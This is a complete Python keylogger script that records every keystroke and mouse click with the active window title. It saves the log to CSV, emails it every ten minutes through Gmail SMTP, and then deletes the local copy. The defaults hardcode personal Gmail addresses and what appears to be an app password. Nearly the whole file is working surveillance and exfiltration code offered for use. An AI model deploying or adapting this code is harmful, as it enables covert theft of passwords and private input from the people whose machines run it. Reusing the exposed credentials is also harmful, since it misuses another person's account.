import time
import pandas as pd
import pynput
import pygetwindow as gw
import schedule
import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders
import os
from datetime import datetime
import threading

# Global lists to store events
clicks = []
keys = []
apps = []

# Default Email Configuration (used if the user selects the default option)
DEFAULT_EMAIL_ADDRESS = "kariskam2000@gmail.com"
DEFAULT_EMAIL_PASSWORD = "sulc xcbe eprl qmyb"
DEFAULT_TO_EMAIL = "benmutie071@gmail.com"
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587

# CSV file path
CSV_FILE = "activity_log.csv"

# Function to get user input for email configuration
def get_user_input():
    print("Email Configuration")
    print("--------------------")
    print("1. Use default settings")
    print("2. Enter new email configuration")

    while True:
        choice = input("Enter your choice (1 or 2): ")
        if choice == '1':
            print("Using default email configuration.")
            return DEFAULT_EMAIL_ADDRESS, DEFAULT_EMAIL_PASSWORD, DEFAULT_TO_EMAIL
        elif choice == '2':
            email_address = input("Enter your email address: ").strip()
            email_password = input("Enter your Gmail app password: ").strip()
            to_email = input("Enter the recipient email address: ").strip()
            
            # Basic validation
            if not email_address or not email_password or not to_email:
                print("Error: All fields are required. Please try again.")
                continue
            
            print("Using custom email configuration.")
            return email_address, email_password, to_email
        else:
            print("Invalid choice. Please enter 1 or 2.")

# Getting the active application
def get_active_app():
    try:
        active_window = gw.getActiveWindow()
        if active_window:
            return active_window.title
        return "Unknown"
    except:
        return "Unknown"

# Mouse listener - callback
def on_click(x, y, button, pressed):
    if pressed:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        app = get_active_app()
        clicks.append({
            "timestamp": timestamp,
            "type": "click",
            "button": str(button),
            "x": x,
            "y": y,
            "app": app
        })

# Keyboard listener callback
def on_press(key):
    try:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        char = key.char if hasattr(key, 'char') and key.char else str(key)
        app = get_active_app()
        keys.append({
            "timestamp": timestamp,
            "type": "key",
            "key": char,
            "app": app
        })
    except:
        pass

# To save data to CSV
def save_to_csv():
    data = clicks + keys
    if not data:
        return None
    df = pd.DataFrame(data)
    df.to_csv(CSV_FILE, index=False)
    return CSV_FILE

# Function used to send email with CSV attachment
def send_email(email_address, email_password, to_email):
    csv_file = save_to_csv()
    if not csv_file or not os.path.exists(csv_file):
        print("No data to send.")
        return

    # Create email
    msg = MIMEMultipart()
    msg['From'] = email_address
    msg['To'] = to_email
    msg['Subject'] = f"Activity Log {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"

    # Attach CSV
    with open(csv_file, 'rb') as f:
        part = MIMEBase('application', 'octet-stream')
        part.set_payload(f.read())
    encoders.encode_base64(part)
    part.add_header(
        'Content-Disposition',
        f'attachment; filename={os.path.basename(csv_file)}'
    )
    msg.attach(part)

    # Send email
    try:
        server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
        server.starttls()
        server.login(email_address, email_password)
        server.sendmail(email_address, to_email, msg.as_string())
        server.quit()
        print(f"Email sent successfully at {datetime.now()}")

        # Clear the lists after sending
        global clicks, keys
        clicks = []
        keys = []
        
        # Hence deleting the csvfile
        os.remove(csv_file)
    except Exception as e:
        print(f"Failed to send email: {e}")

# Function to run the scheduler in a separate thread
def run_scheduler(email_address, email_password, to_email):
    # Pass the email configurations to the send_email function
    schedule.every(10).minutes.do(lambda: send_email(email_address, email_password, to_email))
    while True:
        schedule.run_pending()
        time.sleep(1)

# Start listeners and scheduler
def main():
    # Get user configuration
    email_address, email_password, to_email = get_user_input()

    # Start mouse and keyboard listeners
    mouse_listener = pynput.mouse.Listener(on_click=on_click)
    keyboard_listener = pynput.keyboard.Listener(on_press=on_press)

    # Start listeners in separate threads
    mouse_listener.start()
    keyboard_listener.start()

    # Start scheduler in a separate thread, passing the email configurations
    scheduler_thread = threading.Thread(target=run_scheduler, args=(email_address, email_password, to_email), daemon=True)
    scheduler_thread.start()

    print("\nTracking started. Press Ctrl+C to stop.")
    try:
        while True:
            time.sleep(1)  # Keep the main thread alive
    except KeyboardInterrupt:
        mouse_listener.stop()
        keyboard_listener.stop()
        print("Tracking stopped.")


if __name__ == "__main__":
    main()